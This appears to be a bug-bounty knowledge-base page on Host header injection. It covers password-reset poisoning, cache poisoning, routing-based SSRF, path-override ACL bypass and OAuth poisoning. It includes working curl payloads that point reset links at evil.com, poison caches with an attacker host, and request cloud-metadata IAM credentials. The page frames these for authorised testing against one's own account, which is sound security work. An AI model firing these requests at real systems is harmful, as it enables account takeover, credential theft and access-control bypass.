# Host Header Injection — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model
Apps and proxies routinely trust the `Host` header (or its `X-Forwarded-Host`/`X-Original-URL`
cousins) as an input instead of as routing metadata the client shouldn't control. Four distinct
mechanisms follow from that one trust failure, and they live at DIFFERENT layers — do not conflate
them: (1) password-reset links built from Host → ATO, (2) unkeyed Host reflected into a cached
response body → mass cache poisoning, (3) the proxy's upstream SELECTION is driven by Host →
routing-based SSRF to cloud metadata/internal services, (4) `X-Original-URL`/`X-Rewrite-URL`
override the routed PATH → edge ACL bypass (different layer from #3, never compose with it).

## Testing Checklist
- [ ] Always test against your OWN test account — never request another user's password reset.
- [ ] Password-reset poisoning: override `Host`, then `X-Forwarded-Host`, then both together, then
      `X-Host`; try dual-Host header smuggling (raw socket, second `Host:` line) and
      `userinfo@`/port-confusion parsers (`Host: target:1@evil.com`). Confirm by opening YOUR OWN
      reset email and reading the link's host — ideally inject a Collaborator domain so a
      click/preview-fetch captures the token out-of-band.
- [ ] Cache poisoning: is the injected host REFLECTED into the response body (absolute URL, script
      `src`, `<base href>`, `Location`, canonical/og:url)? Is the response cacheable
      (`X-Cache`/`CF-Cache-Status: HIT`, nonzero `Age`, a `Via:` proxy header)? Does `Vary:`
      include the header you're injecting — if NOT, it's unkeyed and poisonable. Prove it by
      poisoning once, then fetching the SAME key with NO injected header — a clean request
      returning the attacker payload is the proof (mass impact); your own request reflecting it
      back is not.
- [ ] Routing-based SSRF (mechanism 3A): path stays on the request line exactly as normal; only
      `Host` changes (`Host: 169.254.169.254`, `Host: metadata.google.internal` +
      `Metadata-Flavor: Google`, `Host: localhost:6379`, `Host: internal-admin.svc.cluster.local`).
      `X-Original-URL` is IRRELEVANT here — cloud metadata services ignore it.
- [ ] Path-override SSRF/ACL bypass (mechanism 3B, IIS/ASP.NET/Spring-Cloud-Gateway): keep the real
      Host, add `X-Original-URL: /admin` or `X-Rewrite-URL: /internal/metrics`. Diff against a
      direct `GET /admin` the edge blocks — a different status/body proves the override worked.
- [ ] OAuth/OIDC poisoning: does `/oauth/authorize?...&redirect_uri=...` or
      `/.well-known/openid-configuration` reflect an injected Host into `redirect_uri`,
      `issuer`, `authorization_endpoint`, `token_endpoint`, `jwks_uri`? Confirm by proving the
      auth code/token is actually DELIVERED to the attacker host (Collaborator capture), not
      merely reflected in a response body.
- [ ] Header-fuzz sweep beyond `Host`: `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`,
      `X-HTTP-Host-Override`, `Forwarded`, `X-Original-URL`, `X-Rewrite-URL`, `X-Override-URL`,
      `X-Forwarded-Scheme`. Burp Param Miner's "Guess headers" finds unkeyed/cache-affecting ones
      this list misses.

## Technique / Payload Library
```bash
# Password reset poisoning
curl -s -X POST https://$TARGET/forgot-password -H "Host: evil.com" -d '{"email":"your-test@x.com"}'
curl -s -X POST https://$TARGET/forgot-password -H "Host: $TARGET" -H "X-Forwarded-Host: evil.com" -d "email=your-test@x.com"
curl -s -X POST https://$TARGET/forgot-password -H "Host: $TARGET.evil.com" -d "email=your-test@x.com"

# Cache poisoning proof (poison, then clean fetch on same key)
URL="https://$TARGET/?cb=poison$RANDOM"
curl -s "$URL" -H "X-Forwarded-Host: evilcdn.example" >/dev/null
curl -s "$URL" | grep -i "evilcdn.example"   # reflected on a CLEAN request = poisoned

# Routing SSRF
curl -s "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"

# Path-override ACL bypass
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
```

## Known False-Positive Patterns
- Reflected != cached. Cached-for-you != cached-for-others — check `Vary:` and re-test from a
  second IP/incognito before claiming mass impact.
- `Age: 0` + `MISS` every time means no shared cache → no mass impact, demote to Low/self-only.
- A 200 echoing your Host string is NOT SSRF unless the response content actually came from the
  internal target, or your Collaborator fired (blind case).
- Some mailers rewrite links to a fixed `SITE_URL` regardless of Host — a reflected header in the
  HTTP response does not guarantee a poisoned email; verify the actual email body.
- `evil.target.com` reflecting as a subdomain match is not a bug unless you can actually control
  that subdomain (see subdomain-takeover.md) or the regex class is genuinely flawed.

## Evidence Requirements
- Password reset: the reset URL in your own test account's email, hostname pointing at an
  attacker-controlled/Collaborator domain, ideally with the OOB hit captured on click.
- Cache poisoning: two requests on the identical cache key — one injecting the header, one clean —
  both returning the attacker payload.
- Routing SSRF: response body content from the internal target/metadata service, or an OOB
  DNS/HTTP hit on Collaborator for the blind case.
- OAuth/OIDC: the auth code or token actually delivered to the attacker-controlled host.

## Related Writeups
`http-header-injection-10k-host-header.md`,
`cross-site-scripting-xss-xss-in-google-ie-host-header-reflection.md`,
`sql-injectionsqli-bypassing-host-header-to-sql-injection-to-dumping-database-an.md`.

## Sources
skills2/hunt-host-header/SKILL.md, writeups/index.md grep.
